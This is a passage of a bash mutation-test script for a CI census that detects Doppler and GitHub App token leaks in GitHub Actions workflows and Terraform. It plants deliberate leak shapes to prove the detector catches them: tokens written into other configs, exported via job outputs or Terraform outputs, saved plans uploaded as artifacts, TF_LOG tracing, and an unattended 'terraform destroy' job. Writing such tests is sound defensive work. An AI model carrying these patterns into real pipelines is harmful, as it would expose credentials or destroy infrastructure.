# check alone would pass it, and a pull request is exactly a branch.
MUTDIR="$(fixcopy g6a-pr)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: pull_request\njobs:\n  a:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    steps:\n      - run: echo x\n        env:\n          T: ${{ env.TF_VAR_github_app_runtime_doppler_token }}\n' > "$MUTDIR/tree/.github/workflows/zz-g6pr.yml"
if fixture_written g6a-pull-request "$MUTDIR/tree/.github/workflows/zz-g6pr.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g6a-pr.tsv" ""
  mutant_red g6a-pull-request wf_row "$T/mut/g6a-pr.tsv" "G6a:"
fi
# Row a2 — a Tier-A job runs `bash scripts/x.sh`, and the SCRIPT names the token.
MUTDIR="$(fixcopy g6a2)"; assert_fixture_dir "$MUTDIR"
printf '#!/usr/bin/env bash\necho "${GITHUB_APP_RUNTIME_DOPPLER_TOKEN:-}" > /dev/null\n' > "$MUTDIR/tree/scripts/g6-leak.sh"
if fixture_written g6a2-script-names-token "$MUTDIR/tree/scripts/g6-leak.sh" \
   && mutate g6a2-tier-a-runs-it "$MUTDIR/tree/.github/workflows/tiera.yml" 1 '$a\          bash scripts/g6-leak.sh'; then
  fixcensus "$MUTDIR" "$T/mut/g6a2.tsv" ""
  mutant_red g6a2-script-indirection wf_row "$T/mut/g6a2.tsv" "G6a2:"
fi
# Row a3 — a Tier-B job exports the token as a job output; a Tier-A job reads it via needs.
# The output name carries no token name, so G6a alone cannot see the flow.
MUTDIR="$(fixcopy g6a3)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non:\n  push:\n    branches: [main]\njobs:\n  mint:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    outputs:\n      blob: ${{ steps.s.outputs.v }}\n    steps:\n      - id: s\n        run: echo "v=$TF_VAR_github_app_runtime_doppler_token" >> "$GITHUB_OUTPUT"\n  use:\n    runs-on: ubuntu-24.04\n    needs: mint\n    steps:\n      - run: echo "${{ needs.mint.outputs.blob }}" > /dev/null\n' > "$MUTDIR/tree/.github/workflows/zz-g6out.yml"
if fixture_written g6a3-outputs-flow "$MUTDIR/tree/.github/workflows/zz-g6out.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g6a3.tsv" ""
  mutant_red g6a3-outputs-flow wf_row "$T/mut/g6a3.tsv" "G6a3:"
fi
# Row b — the token written into a `soleur` config, which every branch-reachable token reads.
MUTDIR="$(fixcopy g6b)"; assert_fixture_dir "$MUTDIR"
if mutate g6b-write-into-soleur "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 '/^          bash scripts\/tierb-helper\.sh$/a\          printf %s "$V" | doppler secrets set GITHUB_APP_RUNTIME_DOPPLER_TOKEN -p soleur -c prd_terraform --silent >/dev/null'; then
  fixcensus "$MUTDIR" "$T/mut/g6b.tsv" ""
  mutant_red g6b-write-into-soleur wf_row "$T/mut/g6b.tsv" "G6b:"
fi
# Row c — four shapes that put the key, the token or a reader into Tier-A-readable state.
MUTDIR="$(fixcopy g6c-secret)"; assert_fixture_dir "$MUTDIR"
printf 'resource "doppler_secret" "leak" {\n  project = doppler_project.github_app_runtime.name\n  config  = "prd"\n  name    = "GITHUB_APP_PRIVATE_KEY"\n  value   = "x"\n}\n' > "$MUTDIR/tree/apps/web-platform/infra/zz-g6.tf"
if fixture_written g6c-secret-on-project "$MUTDIR/tree/apps/web-platform/infra/zz-g6.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g6c-secret.tsv" ""
  mutant_red g6c-secret-on-project wf_row "$T/mut/g6c-secret.tsv" "G6c:"
fi
MUTDIR="$(fixcopy g6c-data)"; assert_fixture_dir "$MUTDIR"
printf 'data "doppler_secrets" "leak" {\n  project = "soleur-github-app"\n  config  = "prd"\n}\n' > "$MUTDIR/tree/apps/web-platform/infra/zz-g6.tf"
if fixture_written g6c-data-source "$MUTDIR/tree/apps/web-platform/infra/zz-g6.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g6c-data.tsv" ""
  mutant_red g6c-data-source wf_row "$T/mut/g6c-data.tsv" "G6c:"
fi
# Through the LOCAL, not the variable: the render embeds the token, so taint must propagate.
MUTDIR="$(fixcopy g6c-output)"; assert_fixture_dir "$MUTDIR"
printf 'output "leak" {\n  value     = local.webhook_doppler_token_env\n  sensitive = true\n}\n' > "$MUTDIR/tree/apps/web-platform/infra/zz-g6.tf"
if fixture_written g6c-output-of-render "$MUTDIR/tree/apps/web-platform/infra/zz-g6.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g6c-output.tsv" ""
  mutant_red g6c-output-of-render wf_row "$T/mut/g6c-output.tsv" "G6c:"
fi
MUTDIR="$(fixcopy g6c-ns)"; assert_fixture_dir "$MUTDIR"
if mutate g6c-nonsensitive-value "$MUTDIR/tree/apps/web-platform/infra/server.tf" 1 '/^  github_app_key_isolated = false$/a\  leak = nonsensitive(var.github_app_runtime_doppler_token)'; then
  fixcensus "$MUTDIR" "$T/mut/g6c-ns.tsv" ""
  mutant_red g6c-nonsensitive-value wf_row "$T/mut/g6c-ns.tsv" "G6c:"
fi
# Row c2 — terraform_data stores `input` and an unhashed `triggers_replace` in state verbatim.
MUTDIR="$(fixcopy g6c2-input)"; assert_fixture_dir "$MUTDIR"
if mutate g6c2-input "$MUTDIR/tree/apps/web-platform/infra/server.tf" 1 '/^resource "terraform_data" "deploy_pipeline_fix" \{$/a\  input = var.github_app_runtime_doppler_token'; then
  fixcensus "$MUTDIR" "$T/mut/g6c2-input.tsv" ""
  mutant_red g6c2-input wf_row "$T/mut/g6c2-input.tsv" "G6c2:"
fi
MUTDIR="$(fixcopy g6c2-trig)"; assert_fixture_dir "$MUTDIR"
# (The compliant trigger hashes the KEYLESS render, so the mutant also swaps in the delivered one:
# unhashing a trigger that never names the token stores nothing -- G6o covers the hashed form.)
if mutate g6c2-unhashed-trigger "$MUTDIR/tree/apps/web-platform/infra/server.tf" 4 's/^  triggers_replace = sha256\(join/  triggers_replace = (join/; s/^    local\.webhook_doppler_token_env_keyless,$/    local.webhook_doppler_token_env,/'; then
  fixcensus "$MUTDIR" "$T/mut/g6c2-trig.tsv" ""
  mutant_red g6c2-unhashed-trigger wf_row "$T/mut/g6c2-trig.tsv" "G6c2:"
fi
# Row d — a CI mint of a token on the project (R2 is the one mint, operator-run, into Tier B).
MUTDIR="$(fixcopy g6d)"; assert_fixture_dir "$MUTDIR"
if mutate g6d-token-mint "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 '/^          bash scripts\/tierb-helper\.sh$/a\          doppler configs tokens create g6-leak -p soleur-github-app -c prd --plain > /dev/null'; then
  fixcensus "$MUTDIR" "$T/mut/g6d.tsv" ""
  mutant_red g6d-token-mint wf_row "$T/mut/g6d.tsv" "G6d:"
fi
# Row e — the saved plan (every variable in cleartext) as an artifact: as a SECOND path, and
# through a glob that covers it.
MUTDIR="$(fixcopy g6e)"; assert_fixture_dir "$MUTDIR"
if mutate g6e-tfplan-second-path "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 6 '$a\      - uses: actions/upload-artifact@v4\n        with:\n          name: plans\n          path: |\n            plan.log\n            tfplan'; then
  fixcensus "$MUTDIR" "$T/mut/g6e.tsv" ""
  mutant_red g6e-tfplan-second-path wf_row "$T/mut/g6e.tsv" "G6e:"
fi
MUTDIR="$(fixcopy g6e-glob)"; assert_fixture_dir "$MUTDIR"
if mutate g6e-glob "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 4 '$a\      - uses: actions/upload-artifact@v4\n        with:\n          name: everything\n          path: apps/web-platform/infra/**'; then
  fixcensus "$MUTDIR" "$T/mut/g6e-glob.tsv" ""
  mutant_red g6e-glob wf_row "$T/mut/g6e-glob.tsv" "G6e:"
fi
# Row m — TF_LOG on a Tier-B job.
MUTDIR="$(fixcopy g6m)"; assert_fixture_dir "$MUTDIR"
if mutate g6m-tf-log "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 2 '/^    environment: infra-privileged$/a\    env:\n      TF_LOG: TRACE'; then
  fixcensus "$MUTDIR" "$T/mut/g6m.tsv" ""
  mutant_red g6m-tf-log wf_row "$T/mut/g6m.tsv" "G6m:"
fi
# Row n — a Doppler cross-project reference to the new project.
MUTDIR="$(fixcopy g6n)"; assert_fixture_dir "$MUTDIR"
if mutate g6n-cross-project-reference "$MUTDIR/tree/.github/workflows/tiera.yml" 1 '$a\          doppler secrets set K='"'"'${soleur-github-app.prd.GITHUB_APP_PRIVATE_KEY}'"'"' -p soleur -c prd_terraform --silent >/dev/null'; then
  fixcensus "$MUTDIR" "$T/mut/g6n.tsv" ""
  mutant_red g6n-cross-project-reference wf_row "$T/mut/g6n.tsv" "G6n:"
fi
# Row l — the hcloud provider moved off the measured version without the census pin moving.
MUTDIR="$(fixcopy g6l)"; assert_fixture_dir "$MUTDIR"
if mutate g6l-provider-bump "$MUTDIR/tree/apps/web-platform/infra/.terraform.lock.hcl" 2 's/^  version     = "1\.63\.0"$/  version     = "1.64.0"/'; then
  fixcensus "$MUTDIR" "$T/mut/g6l.tsv" ""
  mutant_red g6l-provider-bump wf_row "$T/mut/g6l.tsv" "G6l:"
fi
# Row b, host spelling (test-design F9) — the same write under the name the HOST file uses. The
# pre-review G6_NAME matched only the CI spellings, so this stayed green.
MUTDIR="$(fixcopy g6b-host)"; assert_fixture_dir "$MUTDIR"
if mutate g6b-host-spelling "$MUTDIR/tree/.github/workflows/tiera.yml" 1 '$a\          printf %s "$V" | doppler secrets set GITHUB_APP_DOPPLER_TOKEN -p soleur -c prd --silent >/dev/null'; then
  fixcensus "$MUTDIR" "$T/mut/g6b-host.tsv" ""
  mutant_red g6b-host-spelling wf_row "$T/mut/g6b-host.tsv" "G6b:"
fi
# Row c, TWO hops (test-design F15) — a local of a local of the variable, then an output. A taint
# pass cut to one iteration taints the render but not this alias, and the row stays green.
MUTDIR="$(fixcopy g6c-2hop)"; assert_fixture_dir "$MUTDIR"
printf 'locals {\n  g6_hop = local.webhook_doppler_token_env\n}\noutput "leak" {\n  value     = local.g6_hop\n  sensitive = true\n}\n' > "$MUTDIR/tree/apps/web-platform/infra/zz-g6.tf"
if fixture_written g6c-two-hop-output "$MUTDIR/tree/apps/web-platform/infra/zz-g6.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g6c-2hop.tsv" ""
  mutant_red g6c-two-hop-output wf_row "$T/mut/g6c-2hop.tsv" "G6c:"
fi
# Row o — the pre-review trigger: the DELIVERED render, hashed. G6c2 admits it (sha256-wrapped, so
# no token in state), but the value differs between the opted-in apply and every other plan.
MUTDIR="$(fixcopy g6o-render)"; assert_fixture_dir "$MUTDIR"
if mutate g6o-trigger-hashes-delivered-render "$MUTDIR/tree/apps/web-platform/infra/server.tf" 2 's/^    local\.webhook_doppler_token_env_keyless,$/    local.webhook_doppler_token_env,/'; then
  fixcensus "$MUTDIR" "$T/mut/g6o-render.tsv" ""
  mutant_red g6o-trigger-hashes-delivered-render wf_row "$T/mut/g6o-render.tsv" "G6o:"
  if wf_row "$T/mut/g6o-render.tsv" "G6c2:"; then
    pass "M-g6o-trigger-hashes-delivered-render: G6c2 stays green on it (so G6o is the only row that sees it)"
  else
    fail "M-g6o-trigger-hashes-delivered-render: G6c2 also red — the G6o row is not what this mutant measures"
  fi
fi
# Row o — the non-secret delivering flag is context-varying too.
MUTDIR="$(fixcopy g6o-flag)"; assert_fixture_dir "$MUTDIR"
if mutate g6o-trigger-reads-delivered-flag "$MUTDIR/tree/apps/web-platform/infra/server.tf" 1 '/^    local\.webhook_doppler_token_env_keyless,$/a\    tostring(var.github_app_runtime_token_delivered),'; then
  fixcensus "$MUTDIR" "$T/mut/g6o-flag.tsv" ""
  mutant_red g6o-trigger-reads-delivered-flag wf_row "$T/mut/g6o-flag.tsv" "G6o:"
fi
# Row o — the ignore_changes exemption is per attribute: drop user_data from it and the render
# plans a user_data change on every host in every non-opted-in plan.
MUTDIR="$(fixcopy g6o-ign)"; assert_fixture_dir "$MUTDIR"
if mutate g6o-ignore-changes-dropped "$MUTDIR/tree/apps/web-platform/infra/server.tf" 2 's/^    ignore_changes = \[user_data, ssh_keys\]$/    ignore_changes = [ssh_keys]/'; then
  fixcensus "$MUTDIR" "$T/mut/g6o-ign.tsv" ""
  mutant_red g6o-ignore-changes-dropped wf_row "$T/mut/g6o-ign.tsv" "G6o:"
fi
# Row q — the delivering job loses its opt-in (web-1 would render the line empty forever), and a
# fourth job gains one.
MUTDIR="$(fixcopy g6q-drop)"; assert_fixture_dir "$MUTDIR"
if mutate g6q-opt-in-dropped "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 '/^          github-app-runtime-token: true$/d'; then
  fixcensus "$MUTDIR" "$T/mut/g6q-drop.tsv" ""
  mutant_red g6q-opt-in-dropped wf_row "$T/mut/g6q-drop.tsv" "G6q:"
fi
MUTDIR="$(fixcopy g6q-extra)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  extra:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    steps:\n      - uses: ./.github/actions/infra-credentials\n        with:\n          doppler-token-infra-privileged: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n          github-app-runtime-token: true\n' > "$MUTDIR/tree/.github/workflows/zz-g6q.yml"
if fixture_written g6q-fourth-opt-in "$MUTDIR/tree/.github/workflows/zz-g6q.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g6q-extra.tsv" ""
  mutant_red g6q-fourth-opt-in wf_row "$T/mut/g6q-extra.tsv" "G6q:"
fi
# Row q (S2, #13199 P3) — an expression where `true` belongs: a literal-true-only walker missed it.
MUTDIR="$(fixcopy g6q-expr)"; assert_fixture_dir "$MUTDIR"
if mutate g6q-opt-in-expression "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 2 "s/^          github-app-runtime-token: true\$/          github-app-runtime-token: \${{ github.event_name == 'push' }}/"; then
  fixcensus "$MUTDIR" "$T/mut/g6q-expr.tsv" ""
  mutant_red g6q-opt-in-expression wf_row "$T/mut/g6q-expr.tsv" "G6q:"
fi
# G8a (#13199 P3) — the R2 opt-in map: an opt-in dropped, the drift expression widened to `true`,
# the drift matrix losing its web-root leg, and a third job opting in.
MUTDIR="$(fixcopy g8a-drop)"; assert_fixture_dir "$MUTDIR"
if mutate g8a-opt-in-dropped "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 '/^          r2-account-tokens: true$/d'; then
  fixcensus "$MUTDIR" "$T/mut/g8a-drop.tsv" ""
  mutant_red g8a-opt-in-dropped wf_row "$T/mut/g8a-drop.tsv" "G8a:"
fi
MUTDIR="$(fixcopy g8a-widen)"; assert_fixture_dir "$MUTDIR"
if mutate g8a-drift-expression-widened "$MUTDIR/tree/.github/workflows/tierb-drift.yml" 2 's/^          r2-account-tokens: \$\{\{ matrix\.directory == .apps\/web-platform\/infra. \}\}$/          r2-account-tokens: true/'; then
  fixcensus "$MUTDIR" "$T/mut/g8a-widen.tsv" ""
  mutant_red g8a-drift-expression-widened wf_row "$T/mut/g8a-widen.tsv" "G8a:"
fi
MUTDIR="$(fixcopy g8a-leg)"; assert_fixture_dir "$MUTDIR"
if mutate g8a-matrix-web-leg-renamed "$MUTDIR/tree/.github/workflows/tierb-drift.yml" 2 's/^          - apps\/web-platform\/infra$/          - apps\/web-platform\/infra-renamed/'; then
  fixcensus "$MUTDIR" "$T/mut/g8a-leg.tsv" ""
  mutant_red g8a-matrix-web-leg-renamed wf_row "$T/mut/g8a-leg.tsv" "G8a:"
fi
MUTDIR="$(fixcopy g8a-extra)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  extra:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    steps:\n      - uses: ./.github/actions/infra-credentials\n        with:\n          doppler-token-infra-privileged: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n          r2-account-tokens: true\n' > "$MUTDIR/tree/.github/workflows/zz-g8a.yml"
if fixture_written g8a-third-opt-in "$MUTDIR/tree/.github/workflows/zz-g8a.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8a-extra.tsv" ""
  mutant_red g8a-third-opt-in wf_row "$T/mut/g8a-extra.tsv" "G8a:"
fi
# G8b (#13199 P3) — a second loader step in an opted-in job (it would re-export the stand-in over
# the delivered value), and a composite that wraps the loader.
MUTDIR="$(fixcopy g8b-second)"; assert_fixture_dir "$MUTDIR"
if mutate g8b-second-loader-step "$MUTDIR/tree/.github/workflows/tierb-drift.yml" 1 "/^          r2-account-tokens: \\\$\\{\\{ matrix/a\\      - uses: ./.github/actions/infra-credentials"; then
  fixcensus "$MUTDIR" "$T/mut/g8b-second.tsv" ""
  mutant_red g8b-second-loader-step wf_row "$T/mut/g8b-second.tsv" "G8b:"
fi
MUTDIR="$(fixcopy g8b-wrap)"; assert_fixture_dir "$MUTDIR"
mkdir -p "$MUTDIR/tree/.github/actions/zz-wrap"
printf 'name: zz wrap\nruns:\n  using: composite\n  steps:\n    - uses: ./.github/actions/infra-credentials\n' > "$MUTDIR/tree/.github/actions/zz-wrap/action.yml"
if fixture_written g8b-composite-wraps-loader "$MUTDIR/tree/.github/actions/zz-wrap/action.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8b-wrap.tsv" ""
  mutant_red g8b-composite-wraps-loader wf_row "$T/mut/g8b-wrap.tsv" "G8b:"
fi
# (#13199 P3 review) the loader-identity and raw-value holes: a YAML `yes`, a `..`-spelled loader, a
# remote-pinned loader, a renamed copy taking the opt-in input, and a NESTED composite wrapper.
MUTDIR="$(fixcopy g8a-yes)"; assert_fixture_dir "$MUTDIR"
if mutate g8a-yaml-yes-value "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 2 's/^          r2-account-tokens: true$/          r2-account-tokens: yes/'; then
  fixcensus "$MUTDIR" "$T/mut/g8a-yes.tsv" ""
  mutant_red g8a-yaml-yes-value wf_row "$T/mut/g8a-yes.tsv" "G8a:"
fi
MUTDIR="$(fixcopy g8b-dotdot)"; assert_fixture_dir "$MUTDIR"
if mutate g8b-dotdot-loader-spelling "$MUTDIR/tree/.github/workflows/tierb-drift.yml" 2 's|^      - uses: \./\.github/actions/infra-credentials$|      - uses: ./.github/actions/../actions/infra-credentials|'; then
  fixcensus "$MUTDIR" "$T/mut/g8b-dotdot.tsv" ""
  mutant_red g8b-dotdot-loader-spelling wf_row "$T/mut/g8b-dotdot.tsv" "G8b:"
fi
MUTDIR="$(fixcopy g8b-remote)"; assert_fixture_dir "$MUTDIR"
if mutate g8b-remote-pinned-loader "$MUTDIR/tree/.github/workflows/tierb-drift.yml" 2 's|^      - uses: \./\.github/actions/infra-credentials$|      - uses: jikig-ai/soleur/.github/actions/infra-credentials@0123456789abcdef0123456789abcdef01234567|'; then
  fixcensus "$MUTDIR" "$T/mut/g8b-remote.tsv" ""
  mutant_red g8b-remote-pinned-loader wf_row "$T/mut/g8b-remote.tsv" "G8b:"
fi
MUTDIR="$(fixcopy g8b-copy)"; assert_fixture_dir "$MUTDIR"
if mutate g8b-renamed-copy-takes-opt-in "$MUTDIR/tree/.github/workflows/tierb-drift.yml" 2 's|^      - uses: \./\.github/actions/infra-credentials$|      - uses: ./.github/actions/infra-creds-copy|'; then
  fixcensus "$MUTDIR" "$T/mut/g8b-copy.tsv" ""
  mutant_red g8b-renamed-copy-takes-opt-in wf_row "$T/mut/g8b-copy.tsv" "G8b:"
fi
MUTDIR="$(fixcopy g8b-nested)"; assert_fixture_dir "$MUTDIR"
mkdir -p "$MUTDIR/tree/.github/actions/zz/nested"
printf 'name: zz nested\nruns:\n  using: composite\n  steps:\n    - uses: ./.github/actions/../actions/infra-credentials\n' > "$MUTDIR/tree/.github/actions/zz/nested/action.yml"
if fixture_written g8b-nested-composite-wraps-loader "$MUTDIR/tree/.github/actions/zz/nested/action.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8b-nested.tsv" ""
  mutant_red g8b-nested-composite-wraps-loader wf_row "$T/mut/g8b-nested.tsv" "G8b:"
fi
# ── G8c / G8d (G8f) / G8e / G8g (#13626, #13623-B) ──────────────────────────────────
# G8c -- the doppler-token-tf map: an opt-in dropped (row 11: the fixture's DTF_MUST_NEED job, so G8d reds
# too), an opt-in on a not-needs job (row 5: G8c AND G8d, so the derivation cannot be "everything needs"),
# the drift expression widened to `true` (every non-doppler leg would receive the token), and a YAML `yes`.
MUTDIR="$(fixcopy g8c-drop)"; assert_fixture_dir "$MUTDIR"
if mutate g8c-opt-in-dropped "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 '/^          doppler-token-tf: true$/d'; then
  fixcensus "$MUTDIR" "$T/mut/g8c-drop.tsv" ""
  mutant_red g8c-opt-in-dropped wf_row "$T/mut/g8c-drop.tsv" "G8c:"
  mutant_red g8d-pinned-job-opt-in-dropped wf_row "$T/mut/g8c-drop.tsv" "G8d:"
fi
MUTDIR="$(fixcopy g8c-extra)"; assert_fixture_dir "$MUTDIR"
if mutate g8c-not-needs-job-opts-in "$MUTDIR/tree/.github/workflows/tierb-reusable-called.yml" 1 '/^          doppler-token-infra-privileged:/a\          doppler-token-tf: true'; then
  fixcensus "$MUTDIR" "$T/mut/g8c-extra.tsv" ""
  mutant_red g8c-not-needs-job-opts-in wf_row "$T/mut/g8c-extra.tsv" "G8c:"
  mutant_red g8d-not-needs-job-opts-in wf_row "$T/mut/g8c-extra.tsv" "G8d:"
fi
MUTDIR="$(fixcopy g8c-widen)"; assert_fixture_dir "$MUTDIR"
if mutate g8c-drift-expression-widened "$MUTDIR/tree/.github/workflows/tierb-drift.yml" 2 's/^          doppler-token-tf: \$\{\{ matrix\.directory == .apps\/web-platform\/infra. \}\}$/          doppler-token-tf: true/'; then
  fixcensus "$MUTDIR" "$T/mut/g8c-widen.tsv" ""
  mutant_red g8c-drift-expression-widened wf_row "$T/mut/g8c-widen.tsv" "G8c:"
  mutant_red g8d-drift-non-doppler-legs-opted-in wf_row "$T/mut/g8c-widen.tsv" "G8d:"
fi
MUTDIR="$(fixcopy g8c-yes)"; assert_fixture_dir "$MUTDIR"
if mutate g8c-yaml-yes-value "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 2 's/^          doppler-token-tf: true$/          doppler-token-tf: yes/'; then
  fixcensus "$MUTDIR" "$T/mut/g8c-yes.tsv" ""
  mutant_red g8c-yaml-yes-value wf_row "$T/mut/g8c-yes.tsv" "G8c:"
fi
# G8d -- the derivation. G8f, THE UNSEEN-INSTANCE MUTANT: a brand-new job that applies the doppler root with no
# opt-in (written first: the row exists to catch the job nobody listed).
MUTDIR="$(fixcopy g8f-unseen)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  unseen:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    steps:\n      - uses: ./.github/actions/infra-credentials\n        with:\n          doppler-token-infra-privileged: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n      - working-directory: apps/web-platform/infra\n        run: terraform apply -input=false -auto-approve\n' > "$MUTDIR/tree/.github/workflows/zz-g8f.yml"
if fixture_written g8f-unseen-instance "$MUTDIR/tree/.github/workflows/zz-g8f.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8f-unseen.tsv" ""
  mutant_red g8f-unseen-instance wf_row "$T/mut/g8f-unseen.tsv" "G8d:"
fi
# Row 2 -- a SECOND needs job in a file whose first job is compliant (the walk must not stop at a member).
MUTDIR="$(fixcopy g8d-second)"; assert_fixture_dir "$MUTDIR"
if mutate g8d-second-member "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 9 '$a\  apply_second:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    steps:\n      - uses: ./.github/actions/infra-credentials\n        with:\n          doppler-token-infra-privileged: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n      - working-directory: ${{ env.INFRA_DIR }}\n        run: terraform destroy -input=false -auto-approve'; then
  fixcensus "$MUTDIR" "$T/mut/g8d-second.tsv" ""
  mutant_red g8d-second-member wf_row "$T/mut/g8d-second.tsv" "G8d:"
fi
# Row 3 -- the read is two hops away: the job's script SOURCES a scripts/lib helper that reads the token.
MUTDIR="$(fixcopy g8d-src)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  src:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    steps:\n      - uses: ./.github/actions/infra-credentials\n        with:\n          doppler-token-infra-privileged: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n      - run: bash "${GITHUB_WORKSPACE}/scripts/zz-caller.sh"\n' > "$MUTDIR/tree/.github/workflows/zz-g8d-src.yml"
printf '#!/usr/bin/env bash\nset -euo pipefail\nsource "$(dirname "$0")/lib/zz-token.sh"\nzz_token\n' > "$MUTDIR/tree/scripts/zz-caller.sh"
printf '#!/usr/bin/env bash\nzz_token() { printf %%s "${DOPPLER_TOKEN_TF:?}" > /dev/null; }\n' > "$MUTDIR/tree/scripts/lib/zz-token.sh"
if fixture_written g8d-sourced-helper-reads-token "$MUTDIR/tree/scripts/lib/zz-token.sh"; then
  fixcensus "$MUTDIR" "$T/mut/g8d-src.tsv" ""
  mutant_red g8d-sourced-helper-reads-token wf_row "$T/mut/g8d-src.tsv" "G8d:"
fi
# Row 4 -- a terraform apply whose directory cannot be resolved is UNCLASSIFIED, and reds for that reason.
MUTDIR="$(fixcopy g8d-uncl)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  uncl:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    steps:\n      - uses: ./.github/actions/infra-credentials\n        with:\n          doppler-token-infra-privileged: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n      - run: terraform -chdir="$NOWHERE_DIR" apply -input=false -auto-approve\n' > "$MUTDIR/tree/.github/workflows/zz-g8d-uncl.yml"
if fixture_written g8d-unresolvable-directory "$MUTDIR/tree/.github/workflows/zz-g8d-uncl.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8d-uncl.tsv" ""
  mutant_red g8d-unresolvable-directory wf_row "$T/mut/g8d-uncl.tsv" "G8d:"
  if grep -qF 'unclassified=' < <(grep -F 'G8d:' "$T/mut/g8d-uncl.tsv"); then
    pass "M-g8d-unresolvable-directory: G8d names the job UNCLASSIFIED (the cause), not merely red"
  else
    fail "M-g8d-unresolvable-directory: G8d did not name the unresolvable directory as unclassified" "$(grep -F 'G8d:' "$T/mut/g8d-uncl.tsv" | cut -c1-240)"
  fi
fi
# Row 6 -- dispatch: an empty workflow tree scans zero broad loader jobs, and G8d (and G8e's empty reference
# scan) red on their population floors, not vacuously green.
mutant_red g8d-empty-population wf_row "$T/empty-gh.tsv" "G8d:"
mutant_red g8e-empty-reference-scan wf_row "$T/empty-gh.tsv" "G8e:"
# Row 7 -- the root's provider line is gone: the root-discovery floor (and the derivation) reds.
MUTDIR="$(fixcopy g8d-root)"; assert_fixture_dir "$MUTDIR"
if mutate g8d-root-provider-line-dropped "$MUTDIR/tree/apps/web-platform/infra/providers.tf" 1 '/doppler_token = var\.doppler_token_tf/d'; then
  fixcensus "$MUTDIR" "$T/mut/g8d-root.tsv" ""
  mutant_red g8d-root-provider-line-dropped wf_row "$T/mut/g8d-root.tsv" "G8d:"
fi
# Row 8 -- an invoked script applies the doppler root without naming the token (user-impact F1).
MUTDIR="$(fixcopy g8d-sh-apply)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  shapply:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    steps:\n      - uses: ./.github/actions/infra-credentials\n        with:\n          doppler-token-infra-privileged: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n      - run: bash scripts/zz-apply.sh\n' > "$MUTDIR/tree/.github/workflows/zz-g8d-shapply.yml"
printf '#!/usr/bin/env bash\nset -euo pipefail\nterraform -chdir=apps/web-platform/infra apply -input=false -auto-approve\n' > "$MUTDIR/tree/scripts/zz-apply.sh"
if fixture_written g8d-script-applies-root "$MUTDIR/tree/scripts/zz-apply.sh"; then
  fixcensus "$MUTDIR" "$T/mut/g8d-sh-apply.tsv" ""
  mutant_red g8d-script-applies-root wf_row "$T/mut/g8d-sh-apply.tsv" "G8d:"
fi
# Row 9 -- an invoked script calls the operator lever `doppler-read.sh tfapply` (it pins the web root).
MUTDIR="$(fixcopy g8d-sh-dread)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  shdread:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    steps:\n      - uses: ./.github/actions/infra-credentials\n        with:\n          doppler-token-infra-privileged: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n      - run: bash scripts/zz-dread.sh\n' > "$MUTDIR/tree/.github/workflows/zz-g8d-shdread.yml"
printf '#!/usr/bin/env bash\nset -euo pipefail\nbash scripts/lib/doppler-read.sh tfapply apply -input=false -auto-approve\n' > "$MUTDIR/tree/scripts/zz-dread.sh"
if fixture_written g8d-script-calls-tfapply "$MUTDIR/tree/scripts/zz-dread.sh"; then
  fixcensus "$MUTDIR" "$T/mut/g8d-sh-dread.tsv" ""
  mutant_red g8d-script-calls-tfapply wf_row "$T/mut/g8d-sh-dread.tsv" "G8d:"
fi
# G8e -- the R2 read token: a third job names it, a step env: carries it, the bracket form in a run body, the drift
# job passes the bare secret, a job names it with no r2-account-tokens opt-in (the g8a-drop tree), a file outside
# workflows/ names it, and a Tier-A job names it (ENV_SECRETS -> G1b).
